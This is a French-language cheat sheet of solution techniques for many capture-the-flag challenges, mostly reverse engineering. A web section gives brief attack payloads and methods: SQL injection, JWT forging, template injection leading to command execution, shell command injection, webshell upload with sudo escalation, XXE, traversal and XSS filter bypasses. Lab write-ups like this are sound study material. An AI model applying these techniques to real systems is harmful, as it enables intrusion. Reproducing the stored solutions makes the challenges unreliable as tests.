- **Chaîne de transformations** : 766 — Undo demande d'inverser des transformations → écrire les commandes nues (`base64 -d`, `rev`, `tr`) dans un fichier puis `nc <HOST> <PORT> < /tmp/undo.txt`, sans préfixer `echo`.
- **Rockstar (variante)** : 1_wanna_b3_a_r0ck5tar fournit une autre chanson → exécuter avec l'interpréteur Rockstar et convertir les valeurs numériques en caractères ASCII.
- **Recherche dans un fichier** : First Grep demande de trouver le flag → `grep -a <motif> <fichier>` (ou `grep -R` après dézippage), `-a` forçant la lecture d'un fichier binaire.
- **Décimal vers binaire** : 2warm demande 42 en base 2 → `python3 -c "print(bin(42)[2:])"`.
- **Téléchargement direct** : Nothing Up My Sleeve promet un flag « in-the-clear » → récupérer flag.txt puis l'ouvrir en texte (`curl -O <URL> && cat flag.txt`).
- **Inversion de swaps de bits** : vault-door-8 fournit VaultDoor8.java → relever les swaps successifs et appliquer l'inverse en ordre inverse à chaque caractère.
- **Assembleur dynamique** : Let's get dynamic fournit chall.S → exécuter et tracer le programme (`strace` ou gdb) pour capturer la chaîne construite à l'exécution plutôt que la lire statiquement.
- **Encodage 16 bits** : Transformation donne `''.join(chr((ord(s[i]) << 8) + ord(s[i+1])) ...)` → inverser avec `divmod(ord(c), 256)` pour retrouver les deux caractères d'origine.
- **Assembleur ARM** : ARMssembly 3 demande l'entier imprimé pour un argument fourni → reconstituer le calcul depuis chall_3.S puis formater avec `python3 -c "print(f'{v:08x}')"` (minuscules, sans `0x`).
- **APK et lib native** : droids0 donne zero.apk → `unzip zero.apk -d apk`, extraire la bibliothèque `.so`, puis reproduire le XOR répété avec la clé lue dans le code natif.
- **Assembleur ARM inversé** : ARMssembly 1 demande l'argument qui affiche « win » → résoudre algébriquement les instructions de chall_1.S et afficher la solution en hexadécimal minuscule sur 32 bits.
- **PowerShell réversible** : Powershelly donne la sortie de rev_PS.ps1 → inverser la permutation d'indices puis appliquer le XOR avec la constante du script pour retrouver l'entrée.
- **Reconstruction par index** : vault-door-1 fournit VaultDoor1.java → relever chaque `charAt(i)` comparé et assembler les caractères par index croissant.
- **Reverse/Python** : `keygenme-py` calcule un SHA-256 puis ne garde qu'une tranche → reproduire le hachage du candidat et tronquer à la même longueur que la comparaison (`python3 -c "import hashlib;print(hashlib.sha256(b'<REDACTED>').hexdigest()[:<N>])"`).
- **Reverse/asm** : `Easy as GDB` où `transform` n'applique que des XOR avec la même suite de clés → traiter la transformation comme une involution et la réappliquer au bloc fourni au lieu de déboguer (`objdump -d -M intel | grep -A40 '<transform>'`).
- **Reverse/logique** : `Shop` multiplie prix × quantité sans borne → envoyer une quantité négative (ex. `-1`) pour inverser le total et faire passer le test de solde.
- **Reverse/Android** : `droids1` demande un mot de passe vérifié dans une librairie native → extraire l'APK, désassembler le `.so`, repérer la boucle XOR à clé répétée et reconstruire la clé par plaintext connu (`unzip -o one.apk -d apk1`).
- **Reverse/asm** : `Checkpass` compare `R3(R2(R1(R0(x))))[i]` à une table → inverser les couches substitution/permutation de R3 vers R0 en une seule passe Python, puis valider le binaire (`objdump -d -M intel checkpass`).
- **Reverse/ARM** : `ARMssembly 2` demande l'entier affiché pour un argument fourni → transcrire les instructions ARM en Python, calculer sur 32 bits et formater en hexadécimal minuscule sans `0x` (`qemu-arm ./chall_2 <ARG>`).
- **Reverse/shellcode** : `Rolling My Own` hache chaque chunk de 12 octets en MD5 et exécute 16 octets concaténés via `mmap`+`mprotect` RWX → tester des blocs de 4 caractères dont le MD5 produit des opcodes valides, sans `hlt`/`syscall`/saut sortant (`objdump -D -b binary -m i386:x86-64 chunk.bin`).
- **Reverse/asm** : `asm2` est une boucle additive pure → réécrire `asm2(0x4,0x1f)` en Python, additionner jusqu'à la condition d'arrêt et soumettre le résultat préfixé `0x`.
- **Reverse/ARM** : `ARMssembly 0` contient un `cmp` suivi d'un move conditionnel → reconnaître le maximum de deux entiers, prendre `max(a,b)` et formatter sur 32 bits en hexadécimal minuscule.
- **Reverse/Android** : `droids4` construit le mot de passe via `StringBuilder` avant un XOR natif → émuler la concaténation Java, puis appliquer le XOR natif au résultat et patcher l'APK avant re-signage (`apktool d four.apk`).
- **Reverse/Go** : `gogo` demande un mot de passe à un binaire Go statique 32 bits → extraire les deux tableaux de 32 octets, les XOR entre eux, casser le MD5 de la seconde étape avec un wordlist, puis rejouer la valeur sur le service distant.
- **Reverse/Python** : `crackme-py` génère sa comparaison par ROT47 → appliquer ROT47 à la constante du générateur pour retrouver la chaîne attendue (`tr` avec une table de 47 positions ou `str.translate`).
- **Reverse/ARM** : `ARMssembly 4` fournit un `.S` avec un seul argument → lire les décalages et additions à la main, évaluer sur 32 bits non signés et rendre l'hexadécimal demandé.
- **Reverse/asm** : `asm1` est un calcul court sur `0x3ac` → suivre registre par registre jusqu'au `ret` et convertir la valeur finale en hexadécimal.
- **Reverse/RISC-V** : `riscy business` implémente RC4 avec une clé égale aux 8 premiers octets de l'entrée → dériver la clé connue du préfixe, rejouer le flux RC4 sur le ciphertext extrait (`objdump -d riscy`).
- **Reverse/diff** : `breadth` fournit une version v1 et une version v2 avec une fonction corrigée → comparer les deux binaires pour isoler la fonction modifiée et lire la branche contenant la vraie chaîne (`cmp -l v1 v2` ou `radiff2 v1 v2`).
- **Reverse/VM** : `MATRIX` expose une VM custom et un labyrinthe → décoder l'opcode grid, modéliser les déplacements et résoudre le chemin par BFS avant de l'envoyer au service (`nc <HOST> <PORT>`).
- **Reverse/hooking** : `not crypto` compare secrètement via `memcmp` → compiler une bibliothèque `LD_PRELOAD` qui log les deux buffers, puis lancer le binaire avec `LD_PRELOAD=./hook.so ./notcrypto`.
- **Reverse/Android** : `droids3` obfusque le contrôle dans `sumac()` natif → localiser `sumac` dans la librairie, identifier la clé XOR répétée et déchiffrer la chaîne de l'APK (`unzip -o three.apk -d apk3 && objdump -T lib/*.so`).
- **Reverse/fork** : `Forky` passe un entier à `doNothing()` depuis un processus forké avec `mmap` partagé → poser un breakpoint sur `doNothing` et tracer `clone`/`mmap` pour lire le dernier argument (`gdb ./vuln -ex 'b doNothing' -ex run`).
- **Reverse/asm** : `Bbbbloat` compare des octets par `cmp` immédiat →Extraire la suite des immédiats de comparaison dans le désassemblage (`objdump -d -M intel bbbbloat | grep 'cmp.*0x'`) et les concaténer.
- **Reverse/Python** : `bloat.py` indexe lourdement un fichier chiffré → instrumenter le script pour journaliser l'ordre des indices au lieu d'exécuter tout le graphe, puis reconstruire la chaîne à partir du fichier chiffré.
- **Reverse/CLI** : `file-run1` affiche directement sa réponse → rendre le binaire exécutable et le lancer sans argument (`chmod +x run && ./run`).
- **Reverse/CLI** : `file-run2` attend une entrée au lancement → exécuter le programme avec l'argument demandé (`chmod +x run && ./run 'Hello!'`).
- **Reverse/Java** : `Fresh Java` construit sa chaîne par `charAt` → lire le bytecode avec `javap -c -p KeygenMe.class`, relever les indices et les caractères correspondants, puis reconstituer dans l'ordre.
- **Reverse/GDB** : `GDB Test Drive` perd du temps dans un `sleep` → poser un breakpoint avant l'appel et sauter par-dessus (`gdb ./gdbme -ex 'b *(main+99)' -ex run -ex 'jump *(main+104)'`).
- **Reverse/GDB** : `Keygenme` compare une entrée à une chaîne attendue → casser sur l'appel à `strcmp`/`memcmp` et lire le buffer attendu (`x/s $rsi` ou `x/s $rdi`).
- **Reverse/Python** : `patchme.py` porte une valeur de comparaison en clair → lire le `.py`, identifier la constante de décision et l'utiliser comme entrée pour déchiffrer le fichier joint.
- **Reverse/Java** : `Safe Opener` (source) décode une chaîne Base64 → repérer l'appel à `Base64.getDecoder().decode(...)` et décoder la constante avant de la soumettre au programme.
- **Reverse/pack** : `unpackme` est un UPX avec comparaisons immédiates → décompresser puis relire les `cmp` (`upx -d unpackme-upx -o unpacked && objdump -d -M intel unpacked | grep cmp`).
- **Reverse/Python** : `unpackme.py` chiffre avec Fernet → extraire la clé et le token du script, puis déchiffrer (`Fernet(<KEY>).decrypt(<TOKEN>)`).
- **Reverse/GDB** : `Wizardlike` copie la carte du niveau vers `0x5275a0` à `0x401a6d` → lire ce buffer de travail après la copie plutôt que la zone d'origine (`x/...xb 0x5275a0`).
- **Reverse/Unity** : `No way out` cache sa réponse dans les ressources du jeu Unity → décompacter les assets et scanner les chaînes des fichiers de ressources (`strings AssetStudio/*.assets`).
- **Reverse/CoreWars** : `Ready Gladiator 0` exige une défaite sans égalité → warriors une boucle `JMP 0` qui ne frappe jamais et laisse l'adversaire le détruire.
- **Reverse/CoreWars** : `Ready Gladiator 1` demande une victoire → utiliser un Dwarf qui bombarde par pas de 4 (`ADD #4, 3 / MOV 2, @2 / JMP -2 / DAT 0, 0`).
- **Reverse/CoreWars** : `Ready Gladiator 2` oppose un Gnat à l'Imp → déployer le Gnat à deux processus avec `SPL`/`MOV`/`JMP` pour battre l'Imp 100/100 sur le serveur (`nc <HOST> <PORT>`).
- **Reverse/CLI** : `Reverse` stocke sa chaîne en clair dans `ret` → passer `strings` avant toute désassemblage (`strings ret | grep -i academy`).
- **Reverse/Java** : `SafeOpener` (.class) cache sa valeur dans le bytecode → combiner `javap -c -p SafeOpener.class` et `strings SafeOpener.class` pour lire la constante.
- **Reverse/Android** : `timer` demande d'analyser l'APK → dézipper et scanner le dex en texte (`unzip -o timer.apk -d apk && grep -a -i -E '<PREFIX>' apk/classes.dex`).
- **Reverse/mécanique** : `Virtual Machine 0` encode via des ratios d'engrenages LEGO → relever le nombre de dents de chaque engrenage, calculer le ratio, convertir en hex puis en ASCII.
- **Reverse/mécanique** : `Virtual Machine 1` compose plusieurs ratios → multiplier les rapports intermédiaires pour obtenir chaque caractère et envoyer la suite au service (`nc <HOST> <PORT>`).
- **Reverse/asm** : `ASCII FTW` construit une chaîne avec des `mov` immédiats → lister les `mov BYTE PTR [rbp-...],0x..` de `main` et convertir chaque octet en ASCII (`objdump -d -M intel`).
- **Reverse/patch** : `Need For Speed` (ELF PIE) impose `alarm(1)` et un calcul de clé trop lent → NOP l'appel à `alarm` et remplacer `calculate_key` par sa constante de retour sous gdb.
- **Reverse/asm** : `Bit-O-Asm-1` se résume à `mov eax,<IMM>` → lire l'immédiat, le convertir en décimal et le mettre au format demandé (`objdump -d -M intel`).
- **Reverse/asm** : `Bit-O-Asm-2` stocke `<IMM>` dans `[rbp-4]` puis le recharge dans `eax` → suivre le store/load et convertir la même valeur en décimal.
- **Reverse/asm** : `Bit-O-Asm-3` enchaîne `imul` par 4 puis `add 0x1f5` → appliquer les deux opérations dans l'ordre au registre initial et convertir en décimal.
- **Reverse/asm** : `Bit-O-Asm-4` teste `cmp 0x2710` avant un `sub 0x65` → déterminer la branche prise puis ne soustraire `0x65` que si le saut est effectué.
- **Reverse/GDB** : `GDB baby step 1` place une constante dans `eax` → désassembler `main`, lire le dernier `mov eax,<IMM>` et convertir en décimal (`gdb -q ./debugger0_a -ex 'disassemble main'`).
- **Reverse/GDB** : `GDB baby step 2` accumule dans une boucle → laisser tourner puis lire `eax` à la fin (`gdb ./baby2 -ex 'b *main+<OFF>' -ex run -ex 'p $eax'`).
- **Reverse/GDB** : `GDB baby step 3` demande les octets d'une valeur → afficher les 4 octets en little-endian (`x/4xb <ADDR>`) et les lire dans l'ordre affiché.
- **Reverse/GDB** : `GDB baby step 4` multiplie `eax` par une constante → extraire l'immédiat de l'`imul` et le convertir en décimal (`objdump -d -M intel | grep imul`).
- **Reverse/Python** : `Picker I` évalue `eval(user_input+'()')` → envoyer le nom d'une builtin sans argument pour la faire exécuter directement (ex. une fonction de lecture de fichier).
- **Reverse/Python** : `Picker II` filtre les tokens interdits avant `eval` → contourner le filtre en construisant le mot via concaténation ou formatage de chaîne, puis soumettre l'expression recomposée.
- **Reverse/Python** : `Picker III` expose une table de fonctions → écraser une entrée de `func_table` avec l'adresse de la fonction visée via l'index contrôlé, puis invoquer cette entrée.
- **Reverse/asm** : `Classic Crackme 0x100` décale chaque lettre d'un montant dépendant de la position → inverser le César position par position (soustraire le décalage de l'index) pour retrouver le mot de passe.
- **Reverse/statique** : `FactCheck` assemble sa chaîne par append conditionnels → évaluer statiquement les conditions et ne concaténer que les branches vraies, puis lire le résultat.
- **Reverse/pack** : `packer` est un UPX puis stocke une chaîne hexadécimale → décompresser et décoder les longues runs hex (`upx -d out -o out.d && strings -a out.d | grep -E '^[0-9a-f]{16,}$'`).
- **Reverse/bytecode** : `weirdSnake` est du bytecode Python → désassembler le code obj et repérer la boucle XOR avec sa clé (`python3 -m dis snake` ou `uncompyle6 snake`).
- **Reverse/anti-debug** : `WinAntiDbg0x100` appelle `IsDebuggerPresent` → patcher l'appel (NOP ou retour 0) puis piloter le processus via un debugger `ctypes` maison (`CreateProcessW`/`ReadProcessMemory`).
- **Reverse/PE** : `WinAntiDbg0x200` calcule la chaîne depuis `CONFIG_BUFFER + i + 1` → exécuter l'émulateur fourni avec les plages mémoire du binaire (`python3 _z_430_emu.py <exe> config.bin <start> <end> ...`) et lire le buffer final.
- **Reverse/PE** : `WinAntiDbg0x300` ajoute des contrôles anti-debug sur le même schéma → étendre le script d'émulation aux checks supplémentaires puis relire `CONFIG_BUFFER` après la boucle (`python3 _z_430_emu.py ...`).
- **Reverse/Python** : `vault-door-6` applique un XOR `0x55` à chaque octet → refaire l'opération sur le tableau comparé (`bytes(b ^ 0x55 for b in <ARR>)`).
- **Reverse/PE** : `Binary Instrumentation 1` gonfle un PE32+ de 2,3 Mo en 19 sections → dumper le payload expansé, scanner ses chaînes puis décoder les runs Base64 (`strings payload.bin`).
- **Reverse/PE** : `Binary Instrumentation 2` parle de `WriteFile` mais stocke la chaîne en Base64 → ignorer l'interception et scanner toutes les séquences Base64 du payload avec le script dédié (`python3 _z_bi_b64.py <payload>`).
- **Reverse/bits** : `perplexed` compare octet par octet après une permutation de bits → extraire la table de permutation du code et appliquer la permutation inverse à chaque octet.
- **Reverse/crypto** : `Tap into Hash` chiffre un fichier par XOR avec une chaîne blockchain → réimplémenter la fonction `decode` du source (XOR de chaque bloc avec l'état de hachage courant) et l'appliquer au fichier fourni.
- **Reverse/PRNG** : `Chronohack` seed son générateur avec `time.time()` → reproduire le seed à partir de l'horodatage courant, prédire la valeur attendue et l'envoyer dans la fenêtre de temps (`nc <HOST> <PORT>`).
- **Reverse/prompt** : `Flag Hunters` ne publie pas un refrain caché → injecter dans l'entrée le marqueur de saut de couplet attendu par le parseur pour forcer l'affichage du refrain.
- **Reverse/scramble** : `Quantum Scrambler` annonce un chiffrement par "intrication" → reconstituer l'ordre des opérations de la trace et les inverser de la dernière vers la première.
- **Reverse/asm** : `asm4` applique une transformation sur une chaîne passée en argument → transcrire la boucle sur les caractères en Python et convertir l'entier final en hexadécimal avec `0x`.
- **Reverse/Android** : `M1n10n'5_53cr37` stocke une chaîne Base32 dans une ressource Android → extraire les ressources et décoder la valeur (`aapt dump strings minions.apk` puis `base32 -d`).
- **Reverse/Android** : `Pico Bank` laisse fuir des constantes dans l'APK → décompiler avec `apktool d pico.apk`, lire `strings.xml` pour l'OTP et le smali pour les montants codés en dur.
- **Reverse/Windows** : `B1ll_Gat35` cache sa chaîne dans un binaire Windows → scanner la mémoire du processus ou le fichier avec `strings -a -n 6 <exe> | grep -i <PREFIX>`.
- **Reverse/Java** : `vault-door-3` compare après des permutations imbriquées → inverser les boucles de permutation de la fin vers le début puis appliquer le mapping inverse au tableau attendu.
- **Reverse/Android** : `droids2` reconstruit la clé côté smali et la complète par XOR natif → décompiler, patcher le smali avec la valeur retrouvée, réassembler et signer l'APK (`apktool b two -o two.apk`).
- **Reverse/Java** : `vault-door-7` pack 8 entiers dans une chaîne par décalages → inverser les shifts et masques (`>>>`, `&`) pour reconstruire chaque octet du mot de passe.
- **Reverse/Fernet** : `697 — The Add/On Trap` affiche une fausse chaîne Base64 de 44 caractères avec `=` et parle d'une clé de 32 octets → garder le padding, vérifier la longueur décodée (`python3 -c "import base64;print(len(base64.b64decode(<KEY>)))"`) et utiliser cette clé uniquement pour déchiffrer le vrai ciphertext.
- **Reverse/PE** : `699 — Binary Instrumentation 3` écrit un fichier illisible en `C:\random\` → dumper le payload juste avant le transfert, puis décoder le fragment Base64 repéré (`python dump_payload.py && strings payload_dumped.exe | grep -i <PREFIX>` puis `base64 -d`).
- **Reverse/Java** : `7 — vault-door-training` ne masque rien → lire directement les chaînes de la classe (`strings VaultDoorTraining.class | grep -i -E 'vault|access'`).
- **Reverse/réseau** : `700 — Binary Instrumentation 4` envoie la chaîne sur une socket après validation de la clé → capturer le flux et décoder les fragments Base64 (`nc <HOST> <PORT> | tee out.txt` puis `base64 -d out.txt`).
- **Reverse/Java** : `vault-door-4` mélange littéraux décimaux, hexadécimaux, octaux et `char` → convertir chaque littéral selon sa base vers son caractère ASCII et concaténer dans l'ordre du code.
- **Reverse/pcap** : `717 — Silent Stream` transporte un fichier hexadécimal dans une session TCP → reconstruire le flux, nettoyer les non-hexadécimaux puis inverser (`tshark -r packets.pcap -q -z follow,tcp,raw,0 > stream.txt` puis `xxd -r -p silentstream.hex decoded.bin`).
- **Reverse/asm** : `asm3` combine trois arguments via opérations bit à bit → suivre chaque registre jusqu'au `ret`, évaluer en 32 bits et soumettre le résultat préfixé `0x`.
- **Reverse/CLI** : `731 — Gatekeeper` filtre selon le "type" du nombre → exécuter le binaire, lire le test de parsing/intervalle et fournir une valeur qui le satisfait (`chmod +x gatekeeper && ./gatekeeper`).
- **Reverse/GDB distant** : `737 — JITFP` ne fonctionne que sur l'hôte distant → ouvrir une session ssh avec gdb, récupérer la base PIE via `/proc/<pid>/maps` ou `info proc mappings`, puis casser sur la comparaison et lire le buffer (`disassemble /r main`).
- **Reverse/XOR** : `745 — Hidden Cipher 1` est un UPX avec une boucle XOR indexée → décompresser, récupérer la clé via gdb (`break get_secret / finish / x/6xb $rax`), puis reproduire le XOR en CyberChef avec le motif `Standard`.
- **Reverse/GDB distant** : `751 — Hidden Cipher 2` demande un calcul mathématique avant d'afficher la chaîne → trouver dans Ghidra la fonction qui consomme le résultat, résoudre l'équation, puis l'envoyer au service (`python3 -c "from pwn import *;r=remote('<HOST>',<PORT>);..."`).
- **Reverse** : Autorev 1 envoie 20 ELF encodés en hexadécimal, un par seconde → écrire chaque binaire sur disque avant de le désassembler (`nc <HOST> <PORT> | head -1 | xxd -r -p > /tmp/binary`, puis `objdump -d /tmp/binary | grep -A8 '<main>'`).
- **Reverse** : le délai d'une seconde expire pendant l'analyse dans Autorev 1 → lire la ligne avec pwntools, sauvegarder les octets, puis analyser hors du flux réseau (`from pwn import *`).
- **Reverse** : Bypass Me est setuid et compare une chaîne dérivée de 12 octets codés en dur XORés avec la clé fixe `<REDACTED>` → relever les octets dans Ghidra, appliquer le XOR (involutif), ou poser `break strcmp` et lire `x/s $rsi` sous gdb.
- **Reverse** : Secure Password Database demande une longueur avant d'afficher le buffer de 90 octets alloué par `calloc` → fournir une longueur supérieure à celle du secret pour que `printf` révèle la chaîne décodée.
- **Reverse** : `make_secret()` redécode treize octets avec le XOR `<REDACTED>`, place un nul à l'index 12 et hache les douze octets restants → recalculer ce haché localement et le soumettre à la comparaison via `strtoul`.
- **Décodage** : vault-door-5 combine base64 et URL-encoding → appliquer `base64 -d` puis un URL-decode Python sur la chaîne extraite du source Java.
- **Reverse** : reverse_cipher fournit un binaire et un fichier texte → exécuter le binaire sur une entrée connue, comparer sortie et entrée, puis inverser la transformation octet par octet.
- **Crypto** : OTP Implementation fournit `otp` et `enc_flag.txt` → reconstruire la permutation du jumble puis XORer le texte chiffré avec le flux régénéré.
- **SQLi** : Startup Company concatène le champ `moneys` directement dans une requête SQLite → fermer la chaîne, ajouter une condition et commenter la suite avec `--`.
- **Web** : It is my Birthday présente deux invitations de même MD5 mais de contenus différents → chercher le fichier de cache généré par la collision et le lire directement (`curl -s <HOST>:<PORT>/<CHEMIN_CACHE>`).
- **Crypto** : More Cookies stocke l'état dans un cookie chiffré → modifier le bloc précédent pour piloter un octet du plaintext (bit-flipping AES-CBC) sans connaître la clé.
- **SQLi** : Web Gauntlet 3 limite l'entrée à 25 caractères → supprimer les espaces et utiliser un commentaire court pour compresser le payload tout en gardant une condition vraie.
- **WASM** : Some Assembly Required 2 applique un XOR sur 8 octets → repérer l'instruction `i32.xor` et la constante dans le module, puis inverser la transformation sur la zone comparée.
- **HTTP** : GET aHEAD ne révèle rien dans le corps de la page → interroger les en-têtes de réponse (`curl -I <HOST>:<PORT>/`) et inspecter les champs HTTP.
- **WASM** : Some Assembly Required 1 laisse le secret en clair dans le binaire → `strings fichier.wasm | grep -i flag` avant toute déscompilation.
- **WASM** : Some Assembly Required 3 compare une zone transformée en 0x430 à l'attendu en 0x400 → instancier le module avec Node (`WebAssembly.instantiate`), dumper la mémoire et inverser la transformation.
- **Recon** : Scavenger Hunt cache des informations sur plusieurs pages → énumérer les liens, commentaires et fichiers statiques puis rapatrier chaque page (`curl -s <HOST>:<PORT>/<PAGE>`).
- **Cookie** : Cookies fait varier le comportement selon la valeur du cookie `name` → boucler sur les valeurs bornées et comparer les réponses (`for i in $(seq 0 29); do curl -sb "name=$i" <HOST>:<PORT>/; done`).
- **SQLi** : Web Gauntlet 2 interdit `or`, `and` et `=` → utiliser `||`, `like` ou des comparaisons alternatives pour construire une condition toujours vraie.
- **Session** : Most Cookies utilise une session Flask signée par une clé faible → casser la clé hors ligne avec `flask-unsign` et `rockyou.txt`, puis forger une session administrateur.
- **Inspect** : Insp3ct0r annonce trois parties cachées → récupérer le HTML brut puis les fichiers CSS et JS liés (`curl -s <HOST>:<PORT>/ | grep -i flag`, `curl -s <HOST>:<PORT>/mycss.css`).
- **PHP** : Super Serial désérialise un cookie → construire un objet sérialisé dont la méthode magique lit le fichier cible et place l'objet dans le cookie.
- **WASM** : Some Assembly Required 4 combine XOR dépendant de la position et permutation de paires → convertir en WAT (`wasm2wat`), identifier les deux transformations et les inverser dans l'ordre inverse.
- **XPath** : X marks the spot incline une requête XPath → tester `contains()` sur les nœuds via le paramètre vulnérable et observer la réponse pour extraire les caractères un à un.
- **SSRF** : Bithug expose des webhooks et un moteur de templates → pointer le webhook vers une ressource interne, injecter le template, puis envoyer un packfile git au dépôt cache pour devenir collaborateur.
- **JS** : login cache le secret dans un script chargé par la page → lister les scripts (`curl -s <HOST>:<PORT>/ | grep -o 'src="[^"]*"'`) et décoder les chaînes base64 trouvées dedans.
- **RCE** : caas passe l'entrée à `cowsay` → injecter une substitution de commande `$(...)` dans le champ soumis pour exécuter une commande sur le serveur.
- **SSTI** : notepad filtre les underscores et les chemins absolus → contourner avec des backslashes (`..\..\`) et encoder les underscores en `\x5f` dans le template.
- **JWT** : JAuth accepte `alg=none` → remplacer l'en-tête du token par `none`, supprimer la signature et conserver les claims privilégiés.
- **JWT** : JaWT Scratchpad signe en HS256 avec un secret faible `<REDACTED>` → casser le secret par force brute multiprocessus sur `rockyou.txt` puis forger un token avec le claim administrateur.
- **Traversal** : Forbidden Paths filtre les chemins absolus mais révèle l'arborescence → partir d'un chemin relatif et remonter vers la racine (`../../flag.txt`) dans le paramètre de fichier.
- **LFI** : Includes repose sur un paramètre d'inclusion → tester le paramètre avec un chemin relatif remontant vers le fichier cible, puis lire le contenu inclus dans la réponse.
- **Inspect** : Inspect HTML ne montre rien à l'écran → lire la source (`curl -s <HOST>:<PORT>/`) et examiner les commentaires HTML en fin de page.
- **XSS** : Live Art propage les paramètres du hash dans un `<img>` via `{...params}` → injecter des attributs d'événement depuis le fragment d'URL, contourner le filtre React 17 sur les attributs `on*`, puis soumettre l'URL au bot via `POST /fan-mail {"url": ...}`.
- **Web** : Local Authority laisse des identifiants codés en dur dans `secure.js` et un hash caché dans `login.php` → lire ces deux fichiers, reproduire le formulaire caché `<REDACTED>` vers `admin.php` et le soumettre.
- **Cookie** : Power Cookie portent le contrôle d'accès côté client → observer le `Set-Cookie` initial (`curl -i -c jar.txt <HOST>:<PORT>/guest`) puis forcer la valeur administrative (`curl -i -b "isAdmin=1" <HOST>:<PORT>/`).
- **JS** : Java Script Kiddie affiche une image cassée dont les octets sont générés en JavaScript → réimplémenter la boucle de génération, reconstruire le PNG et scanner le QR code.
- **Recon** : Roboto Sans demande un fichier hors site → récupérer `robots.txt` et décoder chaque entrée encodée en base64 avant de visiter le chemin résultant.
- **Source** : Search source signale un artefact laissé dans les sources → rapatrier les fichiers source exposés et chercher le secret avec `curl -s <HOST>:<PORT>/<FICHIER_SOURCE> | grep -i flag`.
- **Enum** : Secrets cache plusieurs pages → lancer un ffuf sur les chemins courants puis tester chaque réponse 200 (`ffuf -u <HOST>:<PORT>/FUZZ -w wordlist.txt`).
- **DB** : SQL Direct expose PostgreSQL → se connecter directement au serveur (`psql -h <HOST> -p <PORT> -U <USER>`), lister les tables et sélectionner la colonne contenant le secret.
- **SQLi** : SQLiLite demande simplement une connexion → injecter une condition toujours vraie dans le champ utilisateur (`' or 1=1 --`) pour bypasser l'authentification.
- **JS** : Java Script Kiddie 2 casse l'image deux fois → adapter la même reconstruction PNG en appliquant la seconde variante de la boucle JS, puis lire le QR code.
- **Recon** : findme fait suivre une chaîne de redirections → afficher les en-têtes de chaque saut (`curl -sIL <HOST>:<PORT>/`), collecter les valeurs base64 puis les décoder.
- **JWT** : Java Code Analysis!?! utilise un secret JWT trivial `<REDACTED>` et un rôle Admin → forger un token avec le claim de rôle administrateur et ouvrir le livre protégé.
- **Regex** : MatchTheRegex laisse un motif `^a.....y!?` dans un commentaire JS → soumettre une chaîne de longueur exacte correspondant au motif sur `/flag?input=` et lire la réponse.
- **SQLi** : More SQLi accepte l'injection dans le login SQLite → bypasser l'authentification puis utiliser `UNION SELECT` pour extraire les colonnes de la base.
- **Proxy** : msfroggenerator2 est derrière Traefik → injecter un point-virgule dans le paramètre `?url=` pour faire interpréter une seconde directive d'URL (`?url=http://<INTERNE>:8080/?id=x;url=javascript:<PAYLOAD>`).
- **XXE** : SOAP traite du XML dans le formulaire `/data` → déclarer une entité externe pointant sur un fichier local et la référencer dans le corps envoyé.
- **Recon** : where are the robots invite à chercher les robots → `curl -s <HOST>:<PORT>/robots.txt` puis visiter chaque chemin autorisé ou interdit listé.
- **JS** : Bookmarklet fournit un bookmarklet calculant le résultat → réimplémenter sa boucle dans Node ou Python et afficher la valeur produite.
- **HTTP** : IntroToBurp intercale une 2FA entre l'utilisateur et la ressource → intercepter la requête avec Burp et supprimer le paramètre de second facteur avant de la relayer.
- **Source** : Unminify a écrasé tout le code sur une ligne → récupérer la page puis reformater le JavaScript minifié pour lire la logique cachée.
- **Inspect** : WebDecode cache une chaîne base64 dans un commentaire de `/about.html` → lire le HTML brut (`curl -s <HOST>:<PORT>/about.html`) puis décoder la chaîne trouvée.
- **NoSQL** : No Sql Injection construit une requête MongoDB à partir du formulaire de login → injecter des opérateurs (`$ne`, `$regex`) dans les champs username/password.
- **Upload** : Trickster n'accepte que les PNG → utiliser une double extension et préfixer le shell par les magic bytes PNG pour passer le contrôle de type.
- **XSS** : elements applique une CSP stricte et propose un chemin d'éléments → rejouer la chaîne jusqu'au endpoint `/remoteCraft`, puis contourner la CSP via les primitives `chrome.experimental.*` pour exécuter le script.
- **Cookie** : logon vérifie uniquement un cookie non signé sur `/flag` → forger le cookie de rôle administrateur (`Cookie: admin=True`) et requêter la page protégée.
- **PHP** : Apriti sesamo compare deux hachés avec `===` → soumettre des tableaux comme valeurs de mot de passe pour que `sha1()` renvoie `null` des deux côtés.
- **Cookie** : Cookie Monster Secret Recipe encode le cookie en base64 puis en URL → décoder le cookie, modifier la charge puis ré-appliquer l'URL-encode et le base64 avant de le renvoyer.
- **Endpoint** : head-dump expose un endpoint de dump mémoire → localiser `/heapdump`, télécharger le fichier et greper la mémoire à la recherche du secret.
- **WASM** : Pachinko Revisited compile du Verilog en WASM et le compilateur replie `!(x & x)` en `xor -1` → désassembler les instructions `load_imm`, modéliser le circuit avec z3 (`python _z_solve478.py`) puis soumettre la solution.
- **WebSocket** : WebSockFish laisse le score d'échecs pilotable sans authentification → se connecter au socket non authentifié et envoyer un score gagnant convaincant.
- **Upload** : n0s4n1ty 1 propose un upload d'image de profil → déposer un webshell PHP puis exploiter une entrée `sudo` sans mot de passe pour escalader.
- **RCE** : 3v@l évalue une expression dans un calculateur → tester les caractères interdits un par un et employer des équivalents non bloqués pour exécuter du code via `eval`.
- **SSTI** : SSTI2 supprime les caractères sensibles avant rendu Jinja2 → encoder les underscores en `\x5f` dans le template pour retrouver l'accès aux objets Python et exécuter une commande.
- **SSTI** : SSTI1 rend directement l'entrée dans un template Jinja2 → injecter une expression de référence d'objet Python puis enchaîner vers l'exécution de commande.
- **WASM** : Pachinko modélise un circuit NAND avec les noeuds 1-4 en entrée et 5-8 en sortie → construire NOT comme `NAND(x,x)`, puis recréer les autres portes à partir de NAND pour satisfaire le circuit.
- **S/MIME** : secure-email-service expose `GET /api/password` et vérifie les signatures avec `openssl.wasm cms -verify` → récupérer le mot de passe via l'API, signer un message puis observer le chemin de vérification côté serveur.
- **S/MIME** : `reply.html` recopie le Subject d'un courriel envoyé à une adresse interne `<REDACTED>` → placer la charge dans le Subject pour qu'elle apparaisse dans le corps signé renvoyé.
- **S/MIME** : la frontière MIME est générée par un PRNG prévisible avec z3 et deux twists → collecter plusieurs envois signés et résoudre la suite sachant qu'un envoi consomme deux valeurs.
- **MIME** : la regex `^--B(--)?$` renomme la boundary injectée → utiliser `\n--B␠` suivi de `Content-Type : text/html` (espace après les deux-points) et d'un corps base64 pour créer une partie supplémentaire sans déclencher le renommage.
- **MIME** : `openssl.wasm` résout les en-têtes dupliqués ni par le premier ni par le dernier → glisser un faux `Content-Type` autour du vrai `multipart/signed`, puis identifier la version Python du générateur (3.12 ou 3.14) par un envoi à soi-même.
